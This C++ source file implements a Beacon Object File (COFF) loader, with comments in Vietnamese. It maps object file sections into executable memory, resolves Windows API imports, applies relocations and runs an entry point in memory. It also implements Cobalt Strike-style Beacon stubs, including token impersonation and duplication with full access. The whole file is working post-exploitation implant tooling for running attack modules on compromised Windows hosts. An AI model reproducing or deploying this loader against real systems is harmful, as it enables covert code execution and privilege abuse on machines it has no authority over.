#include "BofLoader.h"
#include <iostream>
#include <cstdarg>
#include <cstdio>
#include <cstring>
#include <cstdlib>

thread_local BofLoader* BofLoader::g_activeLoader = nullptr;

BofLoader::~BofLoader() {
    Cleanup();
}

// Biến toàn cục theo từng thread để lưu Token đang mạo danh
thread_local HANDLE g_storedToken = NULL;

static std::unordered_map<std::string, void*> g_beaconValues;

BOOL BofLoader::BeaconAddValueStub(const char* key, void* ptr) {
    if (!key || strlen(key) == 0) return FALSE;

    std::string sKey(key);
    if (g_beaconValues.find(sKey) != g_beaconValues.end()) {
        return FALSE; // Key đã tồn tại
    }

    g_beaconValues[sKey] = ptr;
    return TRUE;
}

void* BofLoader::BeaconGetValueStub(const char* key) {
    if (!key || strlen(key) == 0) return NULL;

    std::string sKey(key);
    auto it = g_beaconValues.find(sKey);
    if (it != g_beaconValues.end()) {
        return it->second;
    }
    return NULL;
}

BOOL BofLoader::BeaconRemoveValueStub(const char* key) {
    if (!key || strlen(key) == 0) return FALSE;

    std::string sKey(key);
    auto it = g_beaconValues.find(sKey);
    if (it != g_beaconValues.end()) {
        g_beaconValues.erase(it);
        return TRUE;
    }
    return FALSE;
}

BOOL BofLoader::BeaconUseTokenStub(HANDLE token) {
    if (!token) return FALSE;

    if (ImpersonateLoggedOnUser(token) || SetThreadToken(NULL, token)) {
        if (g_storedToken) {
            CloseHandle(g_storedToken);
            g_storedToken = NULL;
        }
        DuplicateTokenEx(token, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &g_storedToken);
        return TRUE;
    }
    return FALSE;
}

void BofLoader::BeaconRevertTokenStub() {
    RevertToSelf();
    if (g_storedToken) {
        CloseHandle(g_storedToken);
        g_storedToken = NULL;
    }
}

BOOL BofLoader::BeaconIsAdminStub() {
    BOOL isAdmin = FALSE;
    PSID adminGroup = NULL;
    SID_IDENTIFIER_AUTHORITY ntAuthority = SECURITY_NT_AUTHORITY;

    // Kiểm tra xem Token hiện tại có thuộc nhóm Administrators (S-1-5-32-544) hay không
    if (AllocateAndInitializeSid(&ntAuthority, 2, SECURITY_BUILTIN_DOMAIN_RID,
        DOMAIN_ALIAS_RID_ADMINS, 0, 0, 0, 0, 0, 0, &adminGroup)) 
    {
        CheckTokenMembership(NULL, adminGroup, &isAdmin);
        FreeSid(adminGroup);
    }
    return isAdmin;
}

void BofLoader::SetOutputCallback(OutputCallback cb) {
    m_outputCallback = cb;
}

bool BofLoader::Run(const std::vector<uint8_t>& bofBuffer, 
                    const std::string& entrypoint, 
                    const std::vector<uint8_t>& args) 
{
    if (bofBuffer.empty()) return false;

    g_activeLoader = this;
    bool success = ParseAndExecute(bofBuffer.data(), bofBuffer.size(), entrypoint, args);
    g_activeLoader = nullptr;

    return success;
}

void BofLoader::Cleanup() {
    for (void* ptr : m_allocatedSections) {
        if (ptr) VirtualFree(ptr, 0, MEM_RELEASE);
    }
    m_allocatedSections.clear();
}

void BofLoader::PushOutput(int type, const std::string& msg) {
    if (m_outputCallback) {
        m_outputCallback(type, msg);
    }
}

// --- Beacon Output Stubs ---
void BofLoader::BeaconPrintfStub(int type, const char* fmt, ...) {
    if (!g_activeLoader) return;

    va_list args;
    va_start(args, fmt);
    va_list args_copy;
    va_copy(args_copy, args);
    int len = vsnprintf(nullptr, 0, fmt, args_copy);
    va_end(args_copy);

    if (len > 0) {
        std::string buf(len + 1, '\0');
        vsnprintf(&buf[0], buf.size(), fmt, args);
        buf.resize(len);
        g_activeLoader->PushOutput(type, buf);
    }
    va_end(args);
}

void BofLoader::BeaconOutputStub(int type, const char* data, int len) {
    if (!g_activeLoader || !data || len <= 0) return;
    g_activeLoader->PushOutput(type, std::string(data, len));
}

// --- Beacon Data API Stubs ---
void BofLoader::BeaconDataParseStub(datap* parser, char* buffer, int size) {
    if (!parser) return;
    parser->original = buffer;
    parser->buffer = buffer;
    parser->length = size - 4;
    parser->size = size - 4;
    parser->buffer += 4;

}

char* BofLoader::BeaconDataExtractStub(datap* parser, int* size) {
    if (!parser || parser->length < 4) {
        if (size) *size = 0;
        return NULL;
    }
    uint32_t len = 0;
    memcpy(&len, parser->buffer, 4);
    parser->buffer += 4;
    parser->length -= 4;

    if (parser->length < (int)len) {
        if (size) *size = 0;
        return NULL;
    }

    char* out = parser->buffer;
    parser->buffer += len;
    parser->length -= len;

    if (size) *size = (int)len;
    return out;
}

int BofLoader::BeaconDataIntStub(datap* parser) {
    if (!parser || parser->length < 4) return 0;
    int32_t res = 0;
    memcpy(&res, parser->buffer, 4);
    parser->buffer += 4;
    parser->length -= 4;
    return res;
}

short BofLoader::BeaconDataShortStub(datap* parser) {
    if (!parser || parser->length < 2) return 0;
    int16_t res = 0;
    memcpy(&res, parser->buffer, 2);
    parser->buffer += 2;
    parser->length -= 2;
    return res;
}

int BofLoader::BeaconDataLengthStub(datap* parser) {
    return parser ? parser->length : 0;
}

// --- Beacon Format API Stubs ---
void BofLoader::BeaconFormatAllocStub(formatp* format, int maxsz) {
    if (!format) return;
    format->original = (char*)malloc(maxsz);
    format->buffer = format->original;
    format->length = 0;
    format->size = maxsz;
}

void BofLoader::BeaconFormatResetStub(formatp* format) {
    if (!format) return;
    format->buffer = format->original;
    format->length = 0;
}

void BofLoader::BeaconFormatFreeStub(formatp* format) {
    if (!format) return;
    if (format->original) {
        free(format->original);
        format->original = NULL;
    }
    format->buffer = NULL;
    format->length = 0;
    format->size = 0;
}

void BofLoader::BeaconFormatAppendStub(formatp* format, char* text, int len) {
    if (!format || !text || len <= 0) return;
    if (format->length + len > format->size) return;
    memcpy(format->buffer + format->length, text, len);
    format->length += len;
}

void BofLoader::BeaconFormatPrintfStub(formatp* format, const char* fmt, ...) {
    if (!format || !fmt) return;
    va_list args;
    va_start(args, fmt);
    int remaining = format->size - format->length;
    if (remaining > 0) {
        int written = vsnprintf(format->buffer + format->length, remaining, fmt, args);
        if (written > 0) format->length += written;
    }
    va_end(args);
}

char* BofLoader::BeaconFormatToStringStub(formatp* format, int* size) {
    if (!format) {
        if (size) *size = 0;
        return NULL;
    }
    if (size) *size = format->length;
    return format->buffer;
}

void BofLoader::BeaconFormatIntStub(formatp* format, int value) {
    if (!format) return;
    if (format->length + 4 > format->size) return;
    memcpy(format->buffer + format->length, &value, 4);
    format->length += 4;
}

static std::string GetSymbolName(PIMAGE_SYMBOL sym, const char* pStringTable) {
    if (sym->N.Name.Short == 0) {
        return std::string(pStringTable + sym->N.Name.Long);
    }
    char shortName[9] = { 0 };
    memcpy(shortName, sym->N.ShortName, 8);
    return std::string(shortName);
}

// void* BofLoader::ResolveSymbol(const std::string& symName) {
//     std::string cleanName = symName;
//     if (cleanName.rfind("__imp_", 0) == 0) {
//         cleanName = cleanName.substr(6);
//     }

//     // Output APIs
//     if (cleanName == "BeaconPrintf") return (void*)&BeaconPrintfStub;
//     if (cleanName == "BeaconOutput") return (void*)&BeaconOutputStub;

//     // Data APIs
//     if (cleanName == "BeaconDataParse")   return (void*)&BeaconDataParseStub;
//     if (cleanName == "BeaconDataExtract") return (void*)&BeaconDataExtractStub;
//     if (cleanName == "BeaconDataInt")     return (void*)&BeaconDataIntStub;
//     if (cleanName == "BeaconDataShort")   return (void*)&BeaconDataShortStub;
//     if (cleanName == "BeaconDataLength")  return (void*)&BeaconDataLengthStub;

//     // Format APIs
//     if (cleanName == "BeaconFormatAlloc")    return (void*)&BeaconFormatAllocStub;
//     if (cleanName == "BeaconFormatReset")    return (void*)&BeaconFormatResetStub;
//     if (cleanName == "BeaconFormatFree")     return (void*)&BeaconFormatFreeStub;
//     if (cleanName == "BeaconFormatAppend")   return (void*)&BeaconFormatAppendStub;
//     if (cleanName == "BeaconFormatPrintf")   return (void*)&BeaconFormatPrintfStub;
//     if (cleanName == "BeaconFormatToString") return (void*)&BeaconFormatToStringStub;
//     if (cleanName == "BeaconFormatInt")      return (void*)&BeaconFormatIntStub;

//     // Windows API DFR
//     size_t delim = cleanName.find('$');
//     if (delim != std::string::npos) {
//         std::string dllName = cleanName.substr(0, delim);
//         std::string funcName = cleanName.substr(delim + 1);

//         HMODULE hModule = LoadLibraryA((dllName + ".dll").c_str());
//         if (hModule) {
//             return (void*)GetProcAddress(hModule, funcName.c_str());
//         }
//     }
//     return nullptr;
// }

void* BofLoader::ResolveSymbol(const std::string& symName) {
    std::string cleanName = symName;
    if (cleanName.rfind("__imp_", 0) == 0) {
        cleanName = cleanName.substr(6);
    }

    // Output APIs
    if (cleanName == "BeaconPrintf") return (void*)&BeaconPrintfStub;
    if (cleanName == "BeaconOutput") return (void*)&BeaconOutputStub;

// Token & Privileges APIs (MỚI BỔ SUNG)
    if (cleanName == "BeaconUseToken")    return (void*)&BeaconUseTokenStub;
    if (cleanName == "BeaconRevertToken") return (void*)&BeaconRevertTokenStub;
    if (cleanName == "BeaconIsAdmin")     return (void*)&BeaconIsAdminStub;

// Key-Value Store APIs (MỚI BỔ SUNG)
    if (cleanName == "BeaconAddValue")    return (void*)&BeaconAddValueStub;
    if (cleanName == "BeaconGetValue")    return (void*)&BeaconGetValueStub;
    if (cleanName == "BeaconRemoveValue") return (void*)&BeaconRemoveValueStub;

    // Data APIs
    if (cleanName == "BeaconDataParse")   return (void*)&BeaconDataParseStub;
    if (cleanName == "BeaconDataExtract") return (void*)&BeaconDataExtractStub;
    if (cleanName == "BeaconDataInt")     return (void*)&BeaconDataIntStub;
    if (cleanName == "BeaconDataShort")   return (void*)&BeaconDataShortStub;
    if (cleanName == "BeaconDataLength")  return (void*)&BeaconDataLengthStub;

    // Format APIs
    if (cleanName == "BeaconFormatAlloc")    return (void*)&BeaconFormatAllocStub;
    if (cleanName == "BeaconFormatReset")    return (void*)&BeaconFormatResetStub;
    if (cleanName == "BeaconFormatFree")     return (void*)&BeaconFormatFreeStub;
    if (cleanName == "BeaconFormatAppend")   return (void*)&BeaconFormatAppendStub;
    if (cleanName == "BeaconFormatPrintf")   return (void*)&BeaconFormatPrintfStub;
    if (cleanName == "BeaconFormatToString") return (void*)&BeaconFormatToStringStub;
    if (cleanName == "BeaconFormatInt")      return (void*)&BeaconFormatIntStub;

    // 1. Phân giải theo định dạng DFR (DLL$FunctionName)
    size_t delim = cleanName.find('$');
    if (delim != std::string::npos) {
        std::string dllName = cleanName.substr(0, delim);
        std::string funcName = cleanName.substr(delim + 1);

        HMODULE hModule = LoadLibraryA((dllName + ".dll").c_str());
        if (hModule) {
            return (void*)GetProcAddress(hModule, funcName.c_str());
        }
    }

    // 2. Fallback: Nếu không có dấu '$', tìm trực tiếp trong các DLL hệ thống thông dụng
    const char* defaultDlls[] = { 
        "kernel32.dll", 
        "advapi32.dll", 
        "user32.dll", 
        "wldap32.dll",
        "activeds.dll",
        "ntdll.dll", 
        "ole32.dll" 
    };

    for (const char* dll : defaultDlls) {
        HMODULE hMod = GetModuleHandleA(dll);
        if (!hMod) hMod = LoadLibraryA(dll);
        if (hMod) {
            void* pProc = (void*)GetProcAddress(hMod, cleanName.c_str());
            if (pProc) return pProc;
        }
    }

    return nullptr;
}           

bool BofLoader::ParseAndExecute(const uint8_t* bofData, size_t bofSize, 
                                const std::string& entrypoint, 
                                const std::vector<uint8_t>& args) 
{
    PIMAGE_FILE_HEADER pFileHeader = (PIMAGE_FILE_HEADER)bofData;
    
    if (pFileHeader->Machine != IMAGE_FILE_MACHINE_AMD64) {
        PushOutput(0x1, "[-] Chi ho tro kien truc x64 BOF.");
        return false;
    }

    PIMAGE_SECTION_HEADER pSecHeaders = (PIMAGE_SECTION_HEADER)(bofData + sizeof(IMAGE_FILE_HEADER));
    PIMAGE_SYMBOL pSymbolTable = (PIMAGE_SYMBOL)(bofData + pFileHeader->PointerToSymbolTable);
    const char* pStringTable = (const char*)(pSymbolTable + pFileHeader->NumberOfSymbols);

    std::unordered_map<int, void*> sectionMemMap;

    for (WORD i = 0; i < pFileHeader->NumberOfSections; i++) {
        PIMAGE_SECTION_HEADER sec = &pSecHeaders[i];
        if (sec->SizeOfRawData == 0) continue;

        void* secMem = VirtualAlloc(NULL, sec->SizeOfRawData, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        if (!secMem) return false;

        memcpy(secMem, bofData + sec->PointerToRawData, sec->SizeOfRawData);
        sectionMemMap[i] = secMem;
        m_allocatedSections.push_back(secMem);
    }

    uint64_t* iatTable = (uint64_t*)VirtualAlloc(NULL, sizeof(uint64_t) * pFileHeader->NumberOfSymbols, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!iatTable) return false;
    m_allocatedSections.push_back(iatTable);

    std::vector<uint64_t> resolvedSymbols(pFileHeader->NumberOfSymbols, 0);

    for (DWORD i = 0; i < pFileHeader->NumberOfSymbols; i++) {
        PIMAGE_SYMBOL sym = &pSymbolTable[i];
        std::string name = GetSymbolName(sym, pStringTable);

        if (sym->SectionNumber > 0) {
            void* secBase = sectionMemMap[sym->SectionNumber - 1];
            resolvedSymbols[i] = (uint64_t)secBase + sym->Value;
        } 
        else if (sym->StorageClass == IMAGE_SYM_CLASS_EXTERNAL) {
            void* pFunc = ResolveSymbol(name);
            if (pFunc) {
                iatTable[i] = (uint64_t)pFunc;
                resolvedSymbols[i] = (uint64_t)&iatTable[i];
            } else {
                PushOutput(0x1, "[-] Khong the phan giai symbol: " + name);
            }
        } 
        else {
            resolvedSymbols[i] = 0;
        }

        BYTE auxCount = sym->NumberOfAuxSymbols;
        while (auxCount > 0 && (i + 1) < pFileHeader->NumberOfSymbols) {
            i++;
            resolvedSymbols[i] = 0;
            auxCount--;
        }
    }

    for (WORD i = 0; i < pFileHeader->NumberOfSections; i++) {
        PIMAGE_SECTION_HEADER sec = &pSecHeaders[i];
        if (sec->SizeOfRawData == 0 || sec->NumberOfRelocations == 0) continue;

        PIMAGE_RELOCATION relocs = (PIMAGE_RELOCATION)(bofData + sec->PointerToRelocations);
        uint8_t* secBase = (uint8_t*)sectionMemMap[i];

        for (WORD r = 0; r < sec->NumberOfRelocations; r++) {
            PIMAGE_RELOCATION reloc = &relocs[r];
            uint8_t* patchAddr = secBase + reloc->VirtualAddress;
            uint64_t targetAddr = resolvedSymbols[reloc->SymbolTableIndex];

            switch (reloc->Type) {
                case IMAGE_REL_AMD64_ADDR64: {
                    uint64_t addend = *(uint64_t*)patchAddr;
                    *(uint64_t*)patchAddr = targetAddr + addend;
                    break;
                }
                case IMAGE_REL_AMD64_REL32: 
                case IMAGE_REL_AMD64_REL32_1:
                case IMAGE_REL_AMD64_REL32_2:
                case IMAGE_REL_AMD64_REL32_3:
                case IMAGE_REL_AMD64_REL32_4:
                case IMAGE_REL_AMD64_REL32_5: {
                    int32_t addend = *(int32_t*)patchAddr;
                    int extraOffset = reloc->Type - IMAGE_REL_AMD64_REL32;
                    int64_t diff = (int64_t)targetAddr + addend - ((int64_t)patchAddr + 4 + extraOffset);
                    *(uint32_t*)patchAddr = (uint32_t)diff;
                    break;
                }
                default:
                    break;
            }
        }
    }

    typedef void(*pBofGo)(char* args, int arglen);
    pBofGo goFunc = nullptr;

    for (DWORD i = 0; i < pFileHeader->NumberOfSymbols; i++) {
        PIMAGE_SYMBOL sym = &pSymbolTable[i];
        std::string name = GetSymbolName(sym, pStringTable);

        if (name == entrypoint || name == ("_" + entrypoint)) {
            goFunc = (pBofGo)resolvedSymbols[i];
            break;
        }
        
        BYTE auxCount = sym->NumberOfAuxSymbols;
        while (auxCount > 0 && (i + 1) < pFileHeader->NumberOfSymbols) {
            i++;
            auxCount--;
        }
    }

    if (!goFunc) {
        PushOutput(0x1, "[-] Khong tim thay entrypoint: " + entrypoint);
        return false;
    }

    goFunc((char*)args.data(), (int)args.size());
    return true;
}